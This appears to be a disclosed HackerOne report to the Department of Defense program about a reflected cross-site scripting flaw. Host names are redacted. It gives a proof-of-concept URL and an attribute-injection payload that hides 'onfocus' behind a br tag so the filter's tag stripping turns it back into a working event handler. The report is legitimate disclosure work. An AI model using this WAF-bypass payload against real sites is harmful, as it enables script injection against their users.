---
title: "XSS on https://████/ via ███████ parameter"
type: raw-vuln-report
source: hackerone
program: deptofdefense
platform_id: "1251868"
url: https://hackerone.com/reports/1251868
severity: medium
state: closed
published: 2022-04-07
submitted: 2021-07-05
fetched_at: 2026-11-04
immutable: true
---

# XSS on https://████/ via ███████ parameter

## Report Details
- **Report ID**: 1251868
- **URL**: https://hackerone.com/reports/1251868
- **State**: Closed
- **Severity**: medium
- **Submitted**: 2021-07-05T15:57:36.075Z
- **Disclosed**: 2022-04-07T19:55:49.404Z

## Reporter
- **Username**: homosec
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: deptofdefense

## Vulnerability Information
PoC
```
https://████████/██████=█████████%22%20o%3Cbr%3Enfocus=confirm(1337)%20autofocus%20tabindex=1%20xss
```

Payload
```
 o<br>nfocus=confirm(1337) autofocus tabindex=1 xss
```

WAF bypass
Tags are removed from user input. It is allowed to bypass WAF.
███

## Impact

XSS on https://████████/

## System Host(s)
███

## Affected Product(s) and Version(s)


## CVE Numbers


## Steps to Reproduce
Go to
```
https://█████/██████=████%22%20o%3Cbr%3Enfocus=confirm(1337)%20autofocus%20tabindex=1%20xss
```

## Suggested Mitigation/Remediation Actions




## Attachments
No attachments
